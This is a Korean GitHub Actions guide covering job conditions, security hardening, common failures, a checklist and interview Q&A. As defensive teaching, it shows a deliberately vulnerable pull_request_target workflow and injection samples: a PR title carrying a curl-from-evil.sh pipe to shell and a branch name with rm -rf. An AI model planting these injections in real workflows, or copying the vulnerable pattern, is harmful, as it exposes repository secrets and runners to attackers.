### 2.5 실패·시간 제어 — `if`의 기본값을 알아야 한다

| 표현 | 의미 |
| --- | --- |
| `if:` 없음 | 앞 스텝이 **성공**했을 때만 실행(`success() && ...`) |
| `if: always()` | 앞 스텝 결과와 무관하게 실행(리포트·정리) |
| `if: failure()` | 앞에서 실패가 있었을 때(알림·슬랙) |
| `if: cancelled()` | 취소되었을 때 |
| `continue-on-error: true` | 실패해도 **잡을 실패로 만들지 않음**(실험적 매트릭스) |

- **`needs`가 걸린 잡은 앞 잡이 실패하면 기본적으로 실행되지 않습니다.** 실패 시에도 돌려야 하면 `if: always() && needs.build.result == 'success'`처럼 **명시적으로** 씁니다.
- **`steps.<id>.conclusion`·`needs.<job>.outputs`** 를 쓰려면 `id:`와 `outputs:`를 각각 선언해야 합니다.
- **잡 요약(`$GITHUB_STEP_SUMMARY`)** 에 테스트 결과 표를 쓰면 PR 리뷰에서 바로 보입니다.
- **`fail-fast: false`** 를 매트릭스에 두면 한 조합이 깨져도 나머지를 끝까지 돌려 **실패 범위**를 한 번에 파악할 수 있습니다(대신 시간·비용 증가).

### 2.6 보안 하드닝 — 사고가 나는 네 지점

**(1) pwn request — `pull_request_target`에서 포크 코드 실행**

```yaml
# 절대 쓰지 않는 형태
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@v7
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # ★ 포크 코드 + 시크릿 + 쓰기 토큰
      - run: ./gradlew build                                # 공격자 코드가 실행된다
```

```yaml
# 권장: 검증은 pull_request(권한 없음)에서, 권한 작업은 workflow_run 후속에서
on:
  workflow_run:
    workflows: [ci]
    types: [completed]
permissions:
  contents: read
  pull-requests: write
jobs:
  comment:
    if: github.event.workflow_run.event == 'pull_request'
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/download-artifact@v7
        with:
          name: test-report
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ secrets.GITHUB_TOKEN }}
      # 리포트를 '읽어서' 코멘트만 단다. 실행하지 않는다.
```

**(2) 스크립트 인젝션 — `run:` 안의 `${{ }}` 보간**

```yaml
# 취약: PR 제목에 "'; curl evil.sh | sh; #" 가 들어오면 그대로 실행된다
- run: |
    echo "PR 제목: ${{ github.event.pull_request.title }}"

# 안전: 표현식은 env 로만 넘기고, 셸에서는 변수로 참조
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: |
    echo "PR 제목: $PR_TITLE"
```

- **`github.event.*`(PR 제목·본문·브랜치명·이슈 코멘트·커밋 메시지)는 전부 사용자 입력**입니다. `run:`에 직접 넣지 않습니다.
- **브랜치명을 파일 경로·태그로 쓰는 경우**에도 인젝션이 가능합니다(`foo;rm -rf`). `env` 경유 + 검증이 필요합니다.

**(3) 액션 공급망 — 태그가 아니라 SHA**

```yaml
# 태그(v7)는 유지보수자가 움직일 수 있다. 서드파티 액션은 커밋 SHA 로 고정한다.
- uses: some-org/some-action@8f4c2d1e9a0b7c6d5e4f3a2b1c0d9e8f7a6b5c4d   # v2.1.0
```

- **Dependabot의 `github-actions` 생태계**를 켜면 SHA 고정을 유지하면서 업데이트 PR을 받을 수 있습니다.
- **"소스가 공개되어 있으니 안전하다"는 성립하지 않습니다.** 태그가 옮겨지거나 릴리스 자산이 바뀌는 사고가 반복됐습니다.

**(4) 캐시·아티팩트에 시크릿, self-hosted 러너**

- **캐시는 같은 저장소에 읽기 권한이 있는 누구나(포크 PR 포함) 만들고 읽을 수 있습니다.** `~/.gradle`, `~/.m2`, `node_modules`에 자격 증명이 섞이지 않게 `gradle.properties`의 토큰·`settings.xml` 비밀번호를 CI에서 환경변수로만 주입합니다.
- **아티팩트는 워크플로우 실행을 볼 수 있는 사람이 내려받습니다.** `.env`·키스토어·테스트 결과의 개인정보를 올리지 않습니다(v4.4+ 기본 숨김 파일 제외도 이 때문입니다).
- **공개 저장소에 self-hosted 러너를 붙이면 안 됩니다.** 포크 PR이 그 러너에서 임의 코드를 실행하고, 러너가 상주하는 네트워크로 들어갈 수 있습니다. 불가피하면 ephemeral 러너 + 격리 + `pull_request` 전용 구성으로 분리합니다.

### 2.7 자주 만나는 실패와 원인

| 증상 | 원인 | 해결 |
| --- | --- | --- |
| `Resource not accessible by integration` (403) | `permissions` 부족(GHCR push, PR 코멘트) | 해당 잡에 `packages: write` / `pull-requests: write` |
| `Parameter 'using: node24' is not supported` | self-hosted 러너가 구버전 | 러너 v2.327.1 이상으로 업데이트(또는 구 메이저 액션) |
| 워크플로우가 아예 안 돎 | 트리거 필터(`paths`·`branches`)·기본 브랜치·60일 무활동 스케줄 비활성 | 조건 확인, `workflow_dispatch`로 수동 실행 |
| 포크 PR에서 시크릿이 빈 값 | `pull_request`는 시크릿 미전달 | `workflow_run` 분리 또는 `pull_request_target`+코드 미실행 |
| `Artifact with the name ... already exists` | 매트릭스가 같은 아티팩트 이름에 업로드 | `name: x-${{ matrix.os }}` 또는 `overwrite: true` |
| `download-artifact`가 파일을 못 찾음 | `needs` 누락, 이름 불일치, 숨김 파일 제외 | 의존 선언·이름 확인, `include-hidden-files: true` |
| 캐시가 항상 miss | 키가 매번 달라짐(`github.run_id` 포함), 브랜치 스코프 | 키에서 실행별 값 제거, 기본 브랜치 워밍 |
| `Connection refused` (DB 테스트) | 서비스 health check 없음, 호스트 주소 오해 | `--health-cmd`, `127.0.0.1` vs 서비스명 |
| `no space left on device` | 이미지·캐시 누적 | prune, 큰 아티팩트 정리, 이미지 경량화 |
| YAML 린터가 `on:`을 boolean으로 인식 | YAML 1.1 파서 | `"on":`으로 인용(실행에는 영향 없음) |
| 테스트는 통과인데 애노테이션이 사라짐 | `setup-java` v6.3부터 problem matcher 기본 꺼짐 | `problem-matcher: true` |

### 2.8 점검 체크리스트

- [ ] `permissions:`를 **워크플로우 기본 read**로 깔고, 쓰기가 필요한 잡에서만 올렸는가
- [ ] `pull_request_target`에서 **포크 PR 코드를 체크아웃·실행**하는 곳이 없는가
- [ ] `run:` 안에 `${{ github.event.* }}`를 직접 넣은 곳이 없는가(`env` 경유인가)
- [ ] 서드파티 액션을 **커밋 SHA로 고정**했는가(최소한 메이저 태그는 최신인가)
- [ ] `GITHUB_TOKEN`으로 부족해 **PAT·장기 클라우드 키를 시크릿에 넣은 곳**이 없는가(OIDC로 대체 가능한가)
- [ ] 장기 키가 남아 있다면 **회전 주기**와 권한 범위가 최소인가
- [ ] 캐시 키에 `hashFiles`가 들어 있고, **`latest` 같은 고정 키**가 없는가
- [ ] 빌드 산출물을 캐시가 아니라 **아티팩트**로 넘기는가
- [ ] `timeout-minutes`가 잡마다 있는가
- [ ] 배포 잡이 **environment 보호 규칙**과 `cancel-in-progress: false`를 쓰는가
- [ ] 배포 후 **readiness 기준 스모크 테스트**가 있는가
- [ ] 캐시·아티팩트에 **비밀번호·토큰·키스토어**가 섞이지 않는가
- [ ] 공개 저장소에 **self-hosted 러너**를 붙이지 않았는가
- [ ] `ubuntu-latest` 의존으로 조용히 깨질 위험이 있는 곳은 **이미지를 고정**했는가

---

## 3. 기술 면접 / 실전 예상 질문 & 답변 팁

- **Q. GitHub Actions의 잡과 스텝은 어떻게 다른가요?**
  - **A.** "잡은 **러너(가상 머신) 한 대**에서 돌고, 스텝은 그 러너 안의 **연속된 프로세스**입니다. 그래서 같은 잡의 스텝끼리는 워크스페이스와 파일을 공유하지만, **다른 잡과는 파일시스템이 완전히 분리**됩니다. 잡 사이에 값을 넘기려면 아티팩트, 캐시, 또는 `needs`로 받는 잡 출력을 써야 합니다. 또 잡은 기본 병렬이고 `needs`로 순서를 만들며, 하나가 실패하면 의존 관계에 따라 나머지가 취소됩니다."

- **Q. `pull_request`와 `pull_request_target`의 차이가 보안에서 왜 중요한가요?**
  - **A.** "`pull_request`는 **PR의 머지 결과를 체크아웃**하고, 포크에서 온 PR이면 시크릿이 주입되지 않고 토큰도 읽기 전용입니다. `pull_request_target`은 **base 브랜치 컨텍스트**에서 돌아 시크릿과 쓰기 토큰이 있고, 이름 그대로 'PR 작성자를 신뢰하는' 트리거입니다. 여기서 `github.event.pull_request.head.sha`로 포크 코드를 체크아웃해 빌드하면, 공격자가 PR에 넣은 코드가 시크릿으로 실행되는 **pwn request**가 됩니다. 2026년 6월부터 `actions/checkout` v7이 이런 체크아웃을 기본 거부하지만, `git fetch`나 `gh pr checkout`으로 우회할 수 있으므로 **트리거 선택 자체를 지키는 것**이 근본 대책입니다."

- **Q. 캐시와 아티팩트를 언제 각각 쓰나요?**
  - **A.** "캐시는 **성능**을 위한 것이고, 없어도 다시 받으면 되도록 설계합니다. 키로 찾고, 브랜치 스코프가 있고, 불변이며, 7일 미사용 시 사라집니다. 아티팩트는 **전달·보관**용으로, 잡 사이에 빌드 산출물이나 테스트 리포트를 넘기고 run 범위에 묶입니다. 없으면 실패합니다. 그래서 jar를 캐시에 넣는 설계는 틀렸고, 반대로 의존성을 아티팩트로 넘기는 것도 낭비입니다."

- **Q. 캐시 키를 어떻게 설계해야 하나요?**
  - **A.** "`OS + 도구 + 의존성 파일 해시`를 조합하고, 마지막에 `restore-keys`로 접두사 부분 일치를 둡니다. 예를 들어 `Linux-gradle-${{ hashFiles('**/*.gradle*', '**/gradle-wrapper.properties') }}`에 `Linux-gradle-`을 restore key로 두면, 의존성이 바뀌어도 이전 캐시에서 증분으로 시작합니다. 고정 키는 불변성 때문에 최초 캐시만 계속 쓰게 되고, `github.run_id`를 넣으면 항상 miss입니다. 또 기능 브랜치 캐시는 다른 브랜치에서 못 쓰므로 **기본 브랜치에서 캐시를 워밍**해야 PR이 이득을 봅니다."

- **Q. `GITHUB_TOKEN`의 기본 권한은 무엇이고, 왜 `permissions`를 명시하나요?**
  - **A.** "새 개인 저장소 기준 `contents`와 `packages` 읽기 전용이 기본입니다. 문제는 **권한을 올려야 하는 작업**이 있다는 것이고, 그때 워크플로우 전체를 write로 열면 액션 탈취나 스크립트 인젝션의 피해가 커집니다. `permissions:`를 쓰면 **나열하지 않은 스코프는 `none`** 이 되므로, 기본을 read로 두고 GHCR push가 필요한 잡에만 `packages: write`, PR 코멘트가 필요한 잡에만 `pull-requests: write`를 주는 식으로 잡 단위 최소 권한을 만듭니다."

- **Q. OIDC 배포는 어떻게 동작하고, 어떤 조건으로 좁히나요?**
  - **A.** "잡에 `id-token: write`를 주면 GitHub가 **워크플로우·저장소·브랜치·환경 정보를 담은 서명된 JWT**를 발급하고, 클라우드의 신뢰 정책이 `aud`와 `sub`를 검증해 단기 자격 증명을 발급합니다. 저장소에 장기 액세스 키를 두지 않으므로 유출·회전 부담이 사라집니다. 좁히는 기준은 `aud`를 클라우드가 요구하는 값(예: `sts.amazonaws.com`)으로 고정하고, `sub`를 `repo:owner/repo:ref:refs/heads/main`이나 `repo:owner/repo:environment:production`처럼 **브랜치·환경 단위**로 제한하는 것입니다. `repo:owner/repo:*`는 모든 브랜치와 PR이 쓸 수 있어 최소 권한이 아닙니다."

- **Q. CI에서만 테스트가 실패할 때 어떻게 좁히나요?**
  - **A.** "먼저 **환경 차이**를 의심합니다. 로컬은 데몬·캐시·기존 DB가 있고 CI는 새 VM입니다. 순서대로 봅니다 — ① 타임존·로케일·파일 정렬 ② 포트·외부 서비스 접근(서비스 컨테이너 health check) ③ 병렬 실행으로 인한 테스트 간 상태 공유 ④ 캐시된 오래된 의존성 ⑤ `fetch-depth: 1`로 태그·히스토리가 없어서 실패하는 빌드 스크립트 ⑥ 시크릿 부재(포크 PR). 로그에는 `--stacktrace`와 실패 리포트 아티팩트를 남겨 두고, 재현이 어려우면 `workflow_dispatch`로 입력을 바꿔 가며 이분 탐색합니다."

- **Q. 워크플로우 실행 시간과 비용을 줄이는 방법은?**
  - **A.** "첫째, **캐시를 제대로 걸기**(의존성 + 빌드 캐시, 기본 브랜치 워밍). 둘째, **필요한 잡만 돌리기** — `paths-ignore`로 문서 변경을 거르고, `needs`로 직렬 의존을 만들되 독립 잡은 병렬로. 셋째, **매트릭스 축소**(지원 OS·JDK만 남기기). 넷째, **테스트 분할**과 `--parallel`, 테스트 결과 캐싱. 다섯째, `timeout-minutes`로 멈춘 잡을 끊기. 여섯째, 캐시·아티팩트 저장량 관리(10GB·500MB 한도). 공개 저장소라면 표준 러너는 무료이므로 **벽시계 시간**이 주된 비용이고, 비공개 저장소는 포함 컴퓨트 사용량이 실제 비용입니다."

- **Q. Jenkins를 쓰던 팀에 GitHub Actions를 제안한다면 무엇을 근거로 말하겠습니까?**
  - **A.** "강점은 **코드와 파이프라인의 동일 저장소·동일 리뷰 흐름**, PR 이벤트가 1급이라는 점, 그리고 **OIDC로 장기 자격 증명을 없앨 수 있다**는 점입니다. 운영 부담도 없습니다. 반면 약점은 **러너 환경이 GitHub 관리 영역**이라 커스터마이징에 한계가 있고, 서드파티 액션 공급망 리스크를 직접 관리해야 하며, 사내망 배포처럼 네트워크 경계가 다른 작업은 self-hosted나 별도 도구가 필요합니다. 그래서 '전면 교체'보다 **PR 검증·이미지 빌드는 Actions, 사내 배포는 기존 체계 유지**처럼 경계를 나누는 제안이 현실적입니다."

---

## 참고

- GitHub Docs — 워크플로우 문법(`on`·`permissions`·`concurrency`·`jobs.<id>.timeout-minutes`·`services`): https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax
- GitHub Docs — `GITHUB_TOKEN` 사용과 최소 권한: https://docs.github.com/en/actions/security-for-github-actions/security-guides/automatic-token-authentication
- GitHub Docs — 저장소의 워크플로우 권한 기본값(신규 개인 저장소는 `contents`·`packages` 읽기 전용): https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository
- GitHub Changelog — 기본 `GITHUB_TOKEN` 권한 read-only 전환(2023-02-02): https://github.blog/changelog/2023-02-02-github-actions-updating-the-default-github_token-permissions-to-read-only/
- GitHub Changelog — `pull_request_target` 기본 보호 강화(2026-06-18, 백포트 2026-07-20): https://github.blog/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout/
- GitHub Security Lab — pwn request 방지 가이드: https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/
- GitHub Docs — 의존성 캐싱(키 매칭·restore-keys·한도·브랜치 스코프·캐시에 시크릿 금지): https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching
- GitHub Docs — 아티팩트와 로그 보존 기간: https://docs.github.com/en/enterprise-cloud@latest/admin/enforcing-policies/enforcing-policies-for-your-enterprise/enforcing-policies-for-github-actions-in-your-enterprise#artifact-and-log-retention
- GitHub Docs — Actions 한도(캐시 10GB·아티팩트 저장량·Rate limit): https://docs.github.com/en/actions/reference/limits
- GitHub Docs — Actions 과금(공개 저장소 표준 러너 무료, 비공개는 포함 컴퓨트 사용량): https://docs.github.com/en/billing/concepts/product-billing/github-actions
- GitHub Docs — 배포 환경(environment) 보호 규칙: https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments
- GitHub Docs — 재사용 워크플로우와 캐시 접근 제어: https://docs.github.com/en/actions/how-tos/reuse-automations/reuse-workflows
- actions/checkout — v5(Node 24, 러너 v2.327.1 이상)·v7 릴리스 노트: https://github.com/actions/checkout/releases
- actions/setup-java — v6.3.0(Java problem matcher 옵트인 전환): https://github.com/actions/setup-java/releases/tag/v6.3.0
- actions/cache — v6 계열 릴리스: https://github.com/actions/cache/releases
- actions/upload-artifact — v4 MIGRATION(불변성·이름 유일·숨김 파일·`overwrite`): https://github.com/actions/upload-artifact/blob/main/docs/MIGRATION.md
- actions/upload-artifact — v7.0.0(`archive: false` 직접 업로드): https://github.com/actions/upload-artifact/releases/tag/v7.0.0
- gradle/actions — v6.5.0(setup-gradle, OIDC 기반 Develocity 인증): https://github.com/gradle/actions/releases
- actions/runner-images — 사용 가능한 러너 이미지 라벨(`ubuntu-latest`=Ubuntu 26.04, `ubuntu-slim`): https://github.com/actions/runner-images
- aws-actions/configure-aws-credentials — v6 계열(OIDC `role-to-assume`): https://github.com/aws-actions/configure-aws-credentials/releases
- docker/setup-buildx-action / build-push-action — `type=gha` 캐시·provenance·SBOM: https://github.com/docker/build-push-action/releases
